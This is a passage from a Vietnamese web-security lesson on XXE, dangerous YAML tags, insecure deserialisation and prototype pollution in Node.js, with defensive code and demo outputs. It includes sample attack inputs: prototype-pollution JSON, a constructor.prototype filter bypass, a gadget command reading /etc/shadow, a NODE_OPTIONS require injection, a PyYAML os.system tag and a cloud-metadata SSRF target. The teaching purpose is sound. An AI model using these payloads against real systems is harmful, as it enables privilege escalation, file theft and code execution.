[SAFE] 2) XXE Attack — Local File Read (file://)
  BLOCKED -&gt; ERR_XML_DTD_FORBIDDEN: DOCTYPE and ENTITY declarations are disabled

[SAFE] 3) XXE Attack — SSRF to Cloud Metadata (169.254.169.254)
  BLOCKED -&gt; ERR_XML_DTD_FORBIDDEN: DOCTYPE and ENTITY declarations are disabled

[SAFE] 4) XML Bomb — Billion Laughs (nested entity expansion)
  BLOCKED -&gt; ERR_XML_DTD_FORBIDDEN: DOCTYPE and ENTITY declarations are disabled</div>

<p>Đọc kỹ hai chi tiết trong kết quả trên:</p>
<ul>
  <li><strong>Ở Payload #1 (<code>[UNSAFE] 1)</code>):</strong> bạn sẽ thấy <code>owner=Cuong &amp;amp; Team</code> không đổi <code>&amp;amp;</code> thành <code>&amp;</code> — đó là vì parser demo có lỗ không giải mã (decode) năm thực thể chuẩn của XML, chỉ là chi tiết đơn giản hoá của bản mô phỏng, còn <code>parseXmlSafe()</code> giải mã thực thể chuẩn ra <code>Cuong &amp; Team</code>.</li>
  <li><strong>Ở Payload #4 (XML Bomb):</strong> chỉ <strong>381 byte</strong> XML với <strong>năm tầng lồng ×8</strong> (nhân <code>e0</code> lên 32.768 lần) đã nở lên <strong>524.362 byte</strong>, rồi dừng ngay khi vượt ngưỡng trần an toàn <code>204.800</code> byte của script. Hãy nhớ <strong>524.362 byte chỉ là mức trần an toàn của bản demo</strong> để tránh làm đứng máy bạn, không phải kích thước thật (hàng tỷ ký tự / hàng GB RAM) của đòn Billion Laughs bản gốc 9–10 tầng ×10!</li>
</ul>

<p><strong>Lớp phòng thủ chiều sâu trên cloud cho Payload #3 (IMDSv1 vs. IMDSv2):</strong> Payload #3 đánh vào đường dẫn <strong>IMDSv1</strong> cũ của AWS (<code>GET /latest/meta-data/...</code>). Khi bật bắt buộc <strong>IMDSv2</strong>, tiến trình phải gửi trước một lệnh <code>PUT</code> tới <code>/latest/api/token</code> kèm header riêng (<code>X-aws-ec2-metadata-token-ttl-seconds</code>) rồi mới dùng token đó để đọc metadata — trong khi XXE chỉ gửi được yêu cầu <code>GET</code> đơn giản không kèm header tuỳ chỉnh. Do đó bật IMDSv2 (và đặt <code>HttpPutResponseHopLimit=1</code> cho workload container) khiến XXE/SSRF khó đánh cắp credential IAM hơn rất nhiều. Tuy nhiên, IMDSv2 chỉ là <strong>phòng thủ chiều sâu</strong> chứ <em>không thay thế</em> cho việc tắt DTD ở parser XML, vì XXE vẫn đọc được tệp cục bộ, gọi các dịch vụ HTTP nội bộ khác và kích hoạt bom XML.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Mình viết regex xoá chữ <code>file://</code> và <code>/etc/passwd</code> trước khi parse XML là hết XXE rồi."</strong> Sai ở cả ba mặt! Thứ nhất, XXE vẫn kích hoạt SSRF qua <code>http://169.254.169.254/...</code> hoặc máy chủ nội bộ Docker mà không cần tới chữ <code>file://</code>. Thứ hai, XML hỗ trợ nhiều bảng mã ký tự (UTF-16, UTF-7), mẹo khoảng trắng và <em>thực thể tham số DTD</em> (parameter entity dạng <code>%xxe;</code>) để kéo tệp DTD bên ngoài về nhằm vượt qua bộ lọc chuỗi thô sơ. Thứ ba, bom XML Billion Laughs <em>chẳng dùng một URL nào cả</em>. Đừng bao giờ lập danh sách đen chuỗi trong XML — hãy <strong>tắt hẳn xử lý DTD ngay trong cấu hình bộ phân tích XML</strong> (hoặc bỏ XML sang dùng JSON bất cứ khi nào bạn có quyền chọn giao thức).</p></div>

<h3>3. YAML nguy hiểm và Giải tuần tự hoá không an toàn (Insecure Deserialisation)</h3>
<p>Nhiều bạn nghĩ: <em>"Ồ, XML cũ kỹ rối rắm quá — tụi em dùng YAML và tuần tự hoá đối tượng (object serialisation) cho hiện đại, chắc an toàn."</em> Đáng tiếc là cả YAML lẫn các bộ giải tuần tự hoá đa hình/nhị phân còn có thể <strong>nguy hiểm hơn cả XXE</strong>: thay vì chỉ đọc tệp, chúng có thể chạy thẳng mã thực thi (RCE) ngay trong tiến trình server của bạn!</p>

<p><strong>Vì sao YAML lại nguy hiểm?</strong> Đa số lập trình viên chỉ quen YAML là định dạng cấu hình gọn gàng của <code>docker-compose.yml</code> hay GitHub Actions. Điều ít người để ý là chuẩn YAML đầy đủ hỗ trợ <strong>thẻ kiểu (type tags)</strong> bắt đầu bằng dấu <code>!</code> hoặc <code>!!</code>, ra lệnh cho bộ phân tích dựng ra đối tượng lớp tuỳ ý hoặc hàm thực thi ngay lúc đọc tệp:</p>
<ul>
  <li><strong>Node.js (<code>js-yaml</code>):</strong> ở bản <code>js-yaml</code> v3 cũ, hàm <code>yaml.load()</code> dùng lược đồ lỏng cho phép thẻ <code>!!js/function</code> (chạy thẳng mã JavaScript!) — lập trình viên buộc phải nhớ gọi <code>yaml.safeLoad()</code>. Từ <strong><code>js-yaml</code> v4</strong> trở đi, <code>yaml.load()</code> đã an toàn mặc định (gỡ bỏ thẻ hàm JS/RegExp nguy hiểm khỏi lược đồ mặc định), và bạn có thể siết chặt hơn nữa bằng <code>{ schema: yaml.JSON_SCHEMA }</code>.</li>
  <li><strong>Java / Spring Boot (SnakeYAML):</strong> ở SnakeYAML 1.x, gọi <code>new Yaml().load(untrustedString)</code> cho phép tạo bất kỳ class Java nào qua thẻ như <code>!!javax.script.ScriptEngineManager [...]</code> (lỗ hổng nổi tiếng <strong>CVE-2022-1471</strong>). Hãy nâng lên <strong>Spring Boot 3.1+ (SnakeYAML 2.x)</strong> (lưu ý Spring Boot 3.0.x vẫn đi kèm SnakeYAML 1.33): bản 2.x chặn khởi tạo class tuỳ ý theo mặc định, nhưng với dữ liệu từ bên ngoài bạn vẫn nên truyền tường minh <code>new SafeConstructor(new LoaderOptions())</code> (kèm giới hạn bí danh và độ sâu lồng nhau).</li>
  <li><strong>Python (PyYAML):</strong> gọi <code>yaml.load(data, Loader=yaml.Loader)</code> cho phép chạy <code>!!python/object/apply:os.system ["..."]</code>; luôn luôn phải dùng <code>yaml.safe_load(data)</code>.</li>
</ul>

<p><strong>Còn Giải tuần tự hoá không an toàn (Insecure Deserialisation — CWE-502) là gì?</strong> Mọi ngôn ngữ lớn từng có một công cụ "tiện lợi" để đóng băng rồi rã đông cả cây đối tượng — như <code>ObjectInputStream.readObject()</code> của Java, <code>unserialize()</code> của PHP, <code>pickle.loads()</code> của Python, hay gói npm tai tiếng trước đây là <code>node-serialize</code> (mã hoá hàm dưới nhãn <code>_&#36;&#36;ND_FUNC&#36;&#36;_</code> rồi gọi <code>eval()</code> để chạy lại!). Ngay cả khi định dạng không chứa mã nguồn thô — như luồng nhị phân Java hay Jackson JSON bật <code>enableDefaultTyping()</code> — kẻ tấn công vẫn gửi một payload chỉ tên một <em>class hoàn toàn khác</em> vốn có sẵn trong các thư viện trên classpath máy chủ (gọi là một <strong>gadget — linh kiện</strong>). Khi bộ giải tuần tự hoá khởi tạo class đó hoặc gọi hàm vòng đời (<code>readObject()</code>, <code>toString()</code>, <code>hashCode()</code>, hoặc constructor), một dây chuyền các class có sẵn (<strong>gadget chain — chuỗi linh kiện</strong>) tự kích hoạt lệnh hệ điều hành ngay trước khi controller của bạn kịp chạm tay vào đối tượng trả về!</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng an toàn nhất</span><span class="lz-v"><strong>Định dạng thuần dữ liệu + kiểm lược đồ chặt (schema validation):</strong> <code>JSON.parse()</code> + Zod/Ajv (Node.js) hoặc Jackson ánh xạ vào DTO cố định không bật default typing (Spring Boot), hoặc Protocol Buffers. Chỉ sinh ra kiểu cơ bản, mảng và object thuần — không bao giờ tự tạo class lạ hay chạy hàm.</span></div>
  <div class="lz-layer"><span class="lz-k">YAML an toàn</span><span class="lz-v"><strong>Lược đồ YAML chỉ dữ liệu:</strong> <code>js-yaml</code> v4 với <code>JSON_SCHEMA</code>, Python <code>yaml.safe_load()</code>, Java SnakeYAML <code>SafeConstructor</code> — cấm sạch mọi thẻ kiểu <code>!</code> / <code>!!</code> và đặt giới hạn độ sâu/bí danh (alias).</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng nguy hiểm</span><span class="lz-v"><strong>Bộ giải tuần tự hoá đa hình / chạy mã:</strong> Java <code>ObjectInputStream</code> không có <code>ObjectInputFilter</code>, Jackson <code>enableDefaultTyping()</code>, SnakeYAML 1.x mặc định <code>Yaml()</code>, Python <code>pickle.loads()</code>, PHP <code>unserialize()</code>, <code>js-yaml</code> v3 <code>yaml.load()</code>, <code>node-serialize</code>. Tuyệt đối không đưa dữ liệu ngoài vào tầng này!</span></div>
</div>

<p><strong>Mô phỏng cơ chế thẻ YAML độc, khởi tạo lớp gadget qua trường <code>$type</code>, và kiểm thử HMAC-SHA256 thật:</strong> chương trình <code>chay/sec-6-3-xml-deser/02-yaml-va-deser-nguy-hiem.mjs</code> dùng parser tự viết để <strong>mô phỏng cơ chế</strong> của <code>js-yaml</code> v3 (cho phép thẻ <code>!!js/function</code> đánh giá biểu thức qua <code>new Function()</code>) và bộ giải tuần tự đa hình (tra lớp theo trường <code>$type</code>) — <em>không</em> cài hay chạy thư viện <code>js-yaml</code> thật. Phase B trình diễn cách chặn thuần dữ liệu, còn Phase C chạy xác thực chữ ký HMAC-SHA256 thật bằng module <code>node:crypto</code> có sẵn (<code>crypto.timingSafeEqual</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Chạy trên máy bạn: node chay/sec-6-3-xml-deser/02-yaml-va-deser-nguy-hiem.mjs</span>
<span class="tok-comment">// Bộ giải tuần tự hoá thuần dữ liệu an toàn (trích chay/sec-6-3-xml-deser/02-yaml-va-deser-nguy-hiem.mjs)</span>
export function deserializeSafeUserPreference(jsonText) {
  const raw = JSON.parse(jsonText);
  if (raw === null || typeof raw !== 'object' || Array.isArray(raw)) {
    throw new Error('ERR_INVALID_PAYLOAD: expected a plain JSON object');
  }
  if (Object.hasOwn(raw, '&#36;type')) {
    throw new Error(&#96;ERR_UNALLOWED_TYPE: polymorphic &#36;type field is forbidden (&#36;{raw.&#36;type})&#96;);
  }
  const theme = typeof raw.theme === 'string' &amp;&amp; ALLOWED_THEMES.has(raw.theme) ? raw.theme : null;
  const lang = typeof raw.lang === 'string' &amp;&amp; ALLOWED_LANGS.has(raw.lang) ? raw.lang : null;
  if (!theme || !lang) {
    throw new Error('ERR_SCHEMA_MISMATCH: theme must be light|dark and lang must be vi|en');
  }
  <span class="tok-comment">// Luôn chỉ khởi tạo ĐÚNG một lớp cố định với các trường đã kiểm hợp lệ</span>
  return new UserPreference({ theme, lang });
}</code></pre>

<div class="out">=== PHASE A: UNSAFE YAML &amp; POLYMORPHIC DESERIALIZER ===
[UNSAFE YAML] Benign: { theme: 'dark', lang: 'vi' }
[UNSAFE YAML] Attack: {
  theme: 'dark',
  banner: '[RCE_PROOF] executed inside Node.js pid=31678'
}
[UNSAFE DESER] Attack instantiated class: InternalMaintenanceTask
[UNSAFE DESER] Side effect: [GADGET_TRIGGERED] InternalMaintenanceTask initialized with command="cat /etc/shadow"

=== PHASE B: SAFE DATA-ONLY PARSING ===
[SAFE YAML] Benign -&gt; PASS: { theme: 'dark', lang: 'vi' }
[SAFE YAML] Attack -&gt; BLOCKED: ERR_UNSAFE_YAML_TAG: custom YAML tags are forbidden (!!js/function)
[SAFE DESER] Benign -&gt; PASS: UserPreference { theme: 'dark', lang: 'vi' }
[SAFE DESER] Attack -&gt; BLOCKED: ERR_UNALLOWED_TYPE: polymorphic $type field is forbidden (InternalMaintenanceTask)

=== PHASE C: HMAC-SHA256 INTEGRITY FOR CLIENT-ROUNDTRIPPED JSON ===
[HMAC] Valid token verified -&gt; { theme: 'dark', lang: 'vi' }
[HMAC] Tampered token -&gt; BLOCKED: ERR_TOKEN_TAMPERED: HMAC signature mismatch</div>

<p>Nhìn kỹ dòng <code>[UNSAFE YAML] Attack</code> ở Phase A: trong bản mô phỏng cơ chế của <code>js-yaml</code> v3, chỉ cần bộ phân tích đánh giá thẻ <code>!!js/function</code> là <code>process.pid</code> đã bị thực thi ngay trong Node.js — minh hoạ trực quan vì sao để thẻ YAML biến thành mã thực thi là cực kỳ nguy hiểm! Còn ở <code>[UNSAFE DESER]</code>, ứng dụng chỉ chờ một <code>UserPreference</code> vô hại, vậy mà tin trường <code>$type</code> từ client khiến nó khởi tạo nhầm sang <code>InternalMaintenanceTask</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tụi mình đã mã hoá Base64 đối tượng tuần tự hoá rồi mới bỏ vào cookie (hoặc ô input ẩn), nên người dùng không đọc và không sửa được đâu."</strong> Base64 chỉ là <strong>biểu diễn ký tự (encoding), KHÔNG phải mã hoá bí mật (encryption) và KHÔNG phải chữ ký chống sửa</strong>! Kẻ tấn công nhìn thấy cookie Base64 bắt đầu bằng <code>rO0AB</code> (dấu hiệu đặc trưng của luồng tuần tự hoá Java), <code>Tzo</code> (đối tượng PHP), hay <code>eyJ</code> (JSON) là nhận ra trong hai giây, giải mã ra, nhét payload gadget vào, mã hoá Base64 lại rồi gửi lên. Bất cứ khi nào buộc phải gửi trạng thái vòng qua trình duyệt, chỉ lưu <strong>JSON thuần dữ liệu</strong> (hoặc tốt nhất cất trạng thái phía server trong Redis/PostgreSQL và chỉ phát mã phiên ngẫu nhiên vô nghĩa — xem <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>), và kiểm tra <strong>chữ ký HMAC-SHA256</strong> bằng hàm so sánh hằng thời gian (<code>crypto.timingSafeEqual</code>) <em>trước khi</em> phân tích.</p></div>

<h3>4. Prototype Pollution (Ô nhiễm nguyên mẫu) — cơn ác mộng đặc trưng của JavaScript &amp; Node.js</h3>
<p>Tới đây bạn có thể hỏi: <em>"Tuyệt vời! Bên Node.js tụi em chỉ dùng <code>JSON.parse()</code> thôi. Nó không chạy hàm, không tự dựng class lạ. Vậy API JSON của tụi em miễn nhiễm hoàn toàn với phân tích nguy hiểm rồi chứ?"</em></p>
<p><strong>CHƯA! Vì JavaScript có một cơ chế kế thừa đặc biệt gọi là Chuỗi nguyên mẫu (Prototype Chain), và lạm dụng nó sẽ gây ra Prototype Pollution (Ô nhiễm nguyên mẫu — CWE-1321)!</strong></p>

<p>Hãy dựng mô hình tư duy từ con số 0 bằng một ví dụ ở trường đại học. Tưởng tượng mỗi sinh viên trong lớp có một cuốn sổ tay cá nhân (tương ứng một object JS bình thường như <code>const student = { name: "Cuong" }</code>). Treo ở bảng thông báo chung trước sảnh trường có đúng một cuốn <strong>Sổ Nội Quy Tổng</strong> (chính là <code>Object.prototype</code>). Mỗi lần giảng viên hỏi một thuộc tính của sinh viên — ví dụ <code>student.isAdmin</code> — JavaScript sẽ mở sổ tay riêng của sinh viên ra xem trước. Nếu không thấy <code>isAdmin</code> ở đó, JavaScript <em>chưa chịu dừng lại</em>: nó chạy lên soi tiếp trong <strong>Sổ Nội Quy Tổng</strong> (<code>Object.prototype</code>)! Bình thường, Sổ Nội Quy Tổng không có dòng <code>isAdmin</code>, nên <code>student.isAdmin</code> trả về <code>undefined</code> rất an toàn.</p>
<p>Giờ hãy tưởng tượng kẻ xấu tìm ra cách lẻn lên bảng thông báo chung và viết thêm một dòng <code>isAdmin = true</code> vào <strong>Sổ Nội Quy Tổng</strong> (<code>Object.prototype</code>). Ngay lập tức, <strong>mọi object bình thường trên toàn bộ tiến trình máy chủ Node.js</strong> mà không tự khai báo riêng thuộc tính <code>isAdmin</code> đều bỗng dưng có <code>user.isAdmin === true</code> — kể cả những object sinh viên hoàn toàn mới được tạo ra năm phút sau đó cho người dùng khác!</p>

<p><strong>Làm sao kẻ tấn công chạm được vào <code>Object.prototype</code> chỉ từ một chuỗi JSON thường?</strong> Đây là điểm tinh vi trong JavaScript mà ngay cả nhiều lập trình viên Node.js đi làm rồi cũng bất ngờ:</p>
<ul>
  <li>Trong mã nguồn JS viết trực tiếp kiểu literal <code>const a = { __proto__: { isAdmin: true } }</code>, bộ máy JS hiểu <code>__proto__</code> là cú pháp đặc biệt để đặt nguyên mẫu cho riêng <code>a</code>.</li>
  <li>Nhưng trong <code>JSON.parse('{"__proto__":{"isAdmin":true}}')</code>, hàm <code>JSON.parse()</code> lại coi <code>"__proto__"</code> là một <strong>khoá chuỗi sở hữu bình thường (ordinary own enumerable key)</strong>! Gọi <code>Object.keys(parsed)</code> sẽ in ra nguyên xi <code>['__proto__']</code>.</li>
  <li>Bản thân <code>JSON.parse()</code> lúc này <em>chưa</em> làm ô nhiễm gì cả. Vụ nổ xảy ra ngay dòng code kế tiếp khi backend đưa biến <code>parsed</code> vào một hàm gộp sâu viết ẩu <code>deepMerge(target, source)</code>, hàm clone đệ quy, hoặc hàm gán theo đường dẫn dấu chấm kiểu <code>set(obj, "__proto__.isAdmin", true)</code>! Khi vòng lặp chạy tới bước truy cập <code>target["__proto__"]</code>, JavaScript trỏ thẳng về <strong><code>Object.prototype</code></strong>, và lệnh gán đệ quy bên trong viết thẳng <code>Object.prototype["isAdmin"] = true</code>!</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-3-xml-deser-a2.webp" alt="Cơ chế Prototype Pollution trong JavaScript so với gộp đối tượng an toàn: bên trái, hàm gộp sâu thiếu chốt chặn để khoá độc leo ngược lên sửa bản mẫu chung Object.prototype khiến mọi đối tượng người dùng tách biệt đều tự động kế thừa cờ quyền quản trị; bên phải, chốt chặn khoá nguy hiểm và đối tượng nguyên mẫu null giữ bản mẫu chung hoàn toàn sạch sẽ."></p>
<p><em>Hình trên:</em> vì sao Prototype Pollution là thảm hoạ ở quy mô cả tiến trình. Làm bẩn duy nhất bản mẫu gốc <code>Object.prototype</code> (phía trên bên trái) lập tức làm sai lệch kết quả đọc thuộc tính trên mọi object người dùng tách biệt bên dưới; chặn các khoá nguy hiểm và dùng <code>Object.create(null)</code> (bên phải) chặn đứng payload trước khi nó kịp leo ngược lên.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">1. Nguồn vào (Source)</span><span class="lz-t">JSON hoặc query string lạ</span><span class="lz-d">Kẻ tấn công gửi <code>{"__proto__":{"isAdmin":true}}</code> hoặc <code>{"constructor":{"prototype":{"role":"admin"}}}</code> (hoặc chuỗi query <code>?__proto__[isAdmin]=true</code>).</span></div>
  <div class="lz-step"><span class="lz-k">2. Điểm xả (Sink)</span><span class="lz-t">Hàm merge sâu / gán đường dẫn</span><span class="lz-d">Hàm <code>deepMerge(prefs, req.body)</code> hoặc <code>setByPath(cfg, key, val)</code> viết thiếu kiểm tra đi theo <code>target["__proto__"]</code> hoặc <code>target["constructor"]["prototype"]</code>.</span></div>
  <div class="lz-step"><span class="lz-k">3. Ô nhiễm (Pollution)</span><span class="lz-t">Object.prototype bị sửa</span><span class="lz-d">Bản mẫu gốc dùng chung trong RAM của V8 giờ mang sẵn <code>isAdmin: true</code> hoặc <code>shell: "/bin/sh"</code> suốt vòng đời tiến trình Node.js.</span></div>
  <div class="lz-step"><span class="lz-k">4. Linh kiện (Gadget)</span><span class="lz-t">Code chỗ khác đọc khoá trống</span><span class="lz-d">Câu lệnh kiểm quyền (<code>if (user.isAdmin)</code>), tuỳ chọn <code>child_process.spawn()</code> (<code>options.shell</code> và <code>options.env</code> chứa <code>NODE_OPTIONS</code>), bộ biên dịch template hoặc tuỳ chọn ORM tự kế thừa giá trị của kẻ xấu!</span></div>
</div>

<p><strong>Chứng kiến Prototype Pollution xảy ra THẬT trên bộ máy V8 ngay bây giờ.</strong> Khác với Demo 1 và Demo 2 (chỉ mô phỏng parser có lỗ), script <code>chay/sec-6-3-xml-deser/03-prototype-pollution-va-va-loi.mjs</code> <strong>chạy thật trên V8</strong> — làm ô nhiễm thật <code>Object.prototype</code> trong Node.js (rồi dọn sạch an toàn trong khối <code>finally</code>), chứng minh ba sự thật sống còn: (1) một object sinh viên tạo mới tinh không ai đụng tới bỗng thành <code>isAdmin: true</code>; (2) bản vá nửa vời chỉ chặn <code>__proto__</code> bị vượt mặt ngay lập tức bằng <code>constructor.prototype</code> (cùng đường đi <code>constructor.prototype</code> từng gây ra Lodash <code>CVE-2019-10744</code>); và (3) cờ <code>--disable-proto=throw</code> có sẵn của Node.js kết hợp <code>safeDeepMerge</code> + <code>Object.create(null)</code> khoá chặt lỗ hổng hoàn toàn.</p>

<p><strong>Giải thích nhanh hai cú pháp JavaScript hiện đại dùng ngay dưới đây:</strong></p>
<ul>
  <li><code>Object.hasOwn(obj, key)</code> (chuẩn ES2022 / có sẵn từ Node 16.9+): chỉ trả về <code>true</code> khi <code>key</code> nằm <em>trực tiếp trên chính <code>obj</code></em> — bỏ qua các thuộc tính kế thừa từ <code>Object.prototype</code> (khác với toán tử <code>key in obj</code> hay đọc thẳng <code>obj[key]</code>).</li>
  <li><code>Object.create(null)</code>: tạo một object kiểu từ điển có nguyên mẫu là <code>null</code> thay vì <code>Object.prototype</code> — nó <em>không có</em> <code>__proto__</code>, <em>không có</em> <code>constructor</code>, nên không thể bị leo ngược hay kế thừa thuộc tính ô nhiễm!</li>
</ul>

<pre><code class="language-javascript"><span class="tok-comment">// Chạy trên máy bạn: node chay/sec-6-3-xml-deser/03-prototype-pollution-va-va-loi.mjs</span>
<span class="tok-comment">// Hàm merge an toàn chuẩn production (trích chay/sec-6-3-xml-deser/03-prototype-pollution-va-va-loi.mjs)</span>
const FORBIDDEN_KEYS = new Set(['__proto__', 'constructor', 'prototype']);

export function safeDeepMerge(target, source, maxDepth = 10, depth = 0) {
  if (depth &gt; maxDepth) {
    throw new Error(&#96;ERR_MERGE_DEPTH: nesting exceeds max depth &#36;{maxDepth}&#96;);
  }
  if (!isPlainObject(target) || !isPlainObject(source)) return target;

  for (const key of Object.keys(source)) {
    if (FORBIDDEN_KEYS.has(key)) {
      throw new Error(&#96;ERR_PROTOTYPE_POLLUTION_BLOCKED: forbidden key "&#36;{key}"&#96;);
    }
    const srcVal = source[key];
    if (isPlainObject(srcVal)) {
      const existing = Object.hasOwn(target, key) ? target[key] : undefined;
      if (!isPlainObject(existing)) {
        target[key] = Object.create(null);
      }
      safeDeepMerge(target[key], srcVal, maxDepth, depth + 1);
    } else {
      target[key] = srcVal;
    }
  }
  return target;
}</code></pre>

<div class="out">=== ATTACK 1: __proto__ POLLUTION -&gt; AUTH BYPASS ===
JSON.parse own keys: [ 'theme', '__proto__' ]
ordinaryStudent own keys: [ 'id', 'name' ]
ordinaryStudent.isAdmin (POLLUTED!): true
Object.hasOwn(ordinaryStudent, "isAdmin"): false

=== ATTACK 2: BYPASSING __proto__ FILTER VIA constructor.prototype ===
guestSession.role after halfFixedDeepMerge: admin

=== ATTACK 3: GADGET ILLUSTRATION (child_process options.shell &amp; options.env) ===
spawnOpts.shell (inherited gadget!): /bin/sh
spawnOpts.env (inherited gadget!): { NODE_OPTIONS: '--require /tmp/pwn.js' }
spawnOpts.env.NODE_OPTIONS (inside child env!): --require /tmp/pwn.js

=== DEFENSE: safeDeepMerge + Object.create(null) + --disable-proto=throw ===
[SAFE] Benign merge -&gt; PASS: { theme: 'dark', email: true }
[SAFE] Prototype of safeStore: null
[SAFE] __proto__ payload -&gt; BLOCKED: ERR_PROTOTYPE_POLLUTION_BLOCKED: forbidden key "__proto__"
[SAFE] constructor.prototype payload -&gt; BLOCKED: ERR_PROTOTYPE_POLLUTION_BLOCKED: forbidden key "constructor"
[SAFE] ({}).isAdmin after attacks: undefined
[SAFE] ({}).role after attacks: undefined
[NODE CLI] --disable-proto=throw -&gt; Error: Accessing Object.prototype.__proto__ has been disallowed with --disable-proto=throw</div>

<p>Hãy nhìn thật kỹ dòng 3 đến dòng 5 của output thật từ V8 ở trên — đó là bằng chứng trực quan nhất về Prototype Pollution:</p>
<ul>
  <li><code>ordinaryStudent own keys: [ 'id', 'name' ]</code> — đối tượng sinh viên hoàn toàn KHÔNG có trường <code>isAdmin</code>!</li>
  <li><code>ordinaryStudent.isAdmin (POLLUTED!): true</code> — ấy vậy mà đọc <code>ordinaryStudent.isAdmin</code> lại ra <code>true</code>!</li>
  <li><code>Object.hasOwn(ordinaryStudent, "isAdmin"): false</code> — chứng minh 100% giá trị <code>true</code> đó đến từ bản mẫu chung <code>Object.prototype</code> vừa bị đầu độc!</li>
</ul>
<p><em>Lưu ý về Attack 3:</em> phần này chỉ là <strong>minh hoạ gadget</strong> an toàn (không gọi <code>spawn()</code> thật). Thực tế trong <code>child_process</code> của Node.js, Node đọc <code>options.shell</code> và <code>options.env</code> — còn <code>NODE_OPTIONS</code> chỉ có tác dụng khi nằm bên trong object <code>env</code> của tiến trình con (ví dụ khi <code>Object.prototype.env</code> bị ô nhiễm hoặc một object <code>options.env</code> thường kế thừa khoá <code>NODE_OPTIONS</code> bị ô nhiễm, như chuỗi khai thác Kibana <code>CVE-2019-7609</code>), chứ không phải khoá <code>NODE_OPTIONS</code> nằm trực tiếp trên <code>options</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Mình đã thêm <code>if (key === '__proto__') continue;</code> vào hàm merge rồi, vậy là hết sạch Prototype Pollution!"</strong> Hãy nhìn lại Attack 2 trong output ở trên! Mọi object thường đều kế thừa <code>target['constructor']</code> (chính là hàm tạo <code>Object</code>), và <code>Object['prototype']</code> <em>CHÍNH LÀ</em> <code>Object.prototype</code>! Kẻ tấn công chỉ việc gửi <code>{"constructor":{"prototype":{"role":"admin"}}}</code> là lách gọn qua chốt chặn <code>__proto__</code> và sửa đúng bản mẫu gốc như thường. Tốt hơn cả việc tự viết hàm merge: <strong>đừng bao giờ gộp sâu nguyên khối <code>req.body</code> lạ</strong> — hãy kiểm dữ liệu đầu vào qua lược đồ chặt (Zod/Ajv) để chỉ nhặt đúng danh sách trắng các trường cho phép, dùng <code>Map</code> hoặc <code>Object.create(null)</code> cho bảng khoá-giá trị động, và cân nhắc chạy Node.js với cờ <code>--disable-proto=throw</code> (sau khi test kỹ các gói phụ thuộc).</p></div>

<h3>5. Trên Node.js (Express &amp; lab curl cục bộ) — và Bên Spring Boot (Java)</h3>
<p>Bây giờ ta chuyển toàn bộ nguyên tắc trên thành mã Express/TypeScript thực tế bạn viết cho LabFlow và lúc đi OJT, một phòng lab <code>curl</code> chạy cục bộ trên máy cá nhân, và mã tương đương chuẩn chỉnh bên Spring Boot (Java).</p>

<p><strong>A. Tăng cứng bộ phân tích trên Express + TypeScript</strong> <em>(đoạn mã Express/Zod minh hoạ — không chạy trực tiếp trong bài; áp dụng đúng nguyên tắc đã chứng minh ở Demo 1–3 ở trên)</em>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Mẫu cấu hình parser an toàn trên Express (minh hoạ — dự án thật cần cài express, zod, fast-xml-parser, js-yaml)</span>
import express from 'express';
import { z } from 'zod';
import { XMLParser } from 'fast-xml-parser';
import yaml from 'js-yaml';

const app = express();
app.use(express.json({ limit: '64kb' }));

<span class="tok-comment">// 1. XML an toàn trên Node.js: fast-xml-parser vốn KHÔNG nạp thực thể ngoài (XXE);</span>
<span class="tok-comment">//    đặt processEntities: false để tránh bom thực thể và giữ thư viện luôn mới để vá các lỗi entity-expansion.</span>
<span class="tok-comment">//    (Nếu dùng parser đầy đủ như libxmljs, phải tắt DTD/thực thể ngoài với noent: false &amp; dtdload: false.)</span>
const safeXmlParser = new XMLParser({
  processEntities: false,
  allowBooleanAttributes: false,
});

<span class="tok-comment">// 2. YAML an toàn: js-yaml v4 với JSON_SCHEMA cấm sạch mọi thẻ !! tự tạo</span>
function parseUserYaml(rawYaml) {
  return yaml.load(rawYaml, { schema: yaml.JSON_SCHEMA });
}

<span class="tok-comment">// 3. Cài đặt JSON an toàn: lược đồ Zod strict từ chối mọi khoá lạ (__proto__, constructor)</span>
const PrefsSchema = z.object({
  theme: z.enum(['light', 'dark']),
  lang: z.enum(['vi', 'en']),
}).strict();

app.post('/api/profile/prefs', (req, res) =&gt; {
  const parsed = PrefsSchema.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: 'Invalid preferences' });
  <span class="tok-comment">// Nhặt tường minh từng trường — KHÔNG BAO GIỜ deepMerge(user, req.body)!</span>
  const { theme, lang } = parsed.data;
  return res.json({ saved: { theme, lang } });
});</code></pre>

<p><strong>B. Tự tay bắn <code>curl</code> vào server HTTP có lỗi vs. đã vá trên máy của bạn:</strong> bài đã chuẩn bị sẵn một server HTTP không cần cài gói ở tệp <code>chay/sec-6-3-xml-deser/05-lab-http-cuc-bo.mjs</code>, chỉ nghe trên <code>127.0.0.1:18563</code>. Trước khi chạy <code>curl</code>, hãy xem nhanh cấu trúc 6 endpoint của lab để nắm rõ từng đường dẫn kiểm thử cái gì:</p>

<table>
  <thead>
    <tr>
      <th>Endpoint</th>
      <th>Hành vi bên trong <code>05-lab-http-cuc-bo.mjs</code></th>
      <th>Kết quả &amp; mã HTTP mong đợi</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>GET /api/admin-check</code></td>
      <td>Tạo object thường mới tinh <code>{ id, name }</code> rồi kiểm <code>currentUser.isAdmin</code></td>
      <td><code>403 DENIED</code> lúc bình thường; lật thành <code>200 GRANTED_ADMIN</code> nếu <code>Object.prototype</code> bị ô nhiễm</td>
    </tr>
    <tr>
      <td><code>POST /safe/profile-prefs</code></td>
      <td>Gộp JSON body vào <code>Object.create(null)</code> bằng <code>safeDeepMerge()</code></td>
      <td><code>400</code> (<code>ERR_PROTOTYPE_POLLUTION_BLOCKED</code>) khi gặp <code>__proto__</code>/<code>constructor</code>; <code>200</code> với JSON sạch</td>
    </tr>
    <tr>
      <td><code>POST /vuln/profile-prefs</code></td>
      <td>Gộp JSON body bằng <code>unsafeDeepMerge()</code> (thiếu chốt chặn khoá)</td>
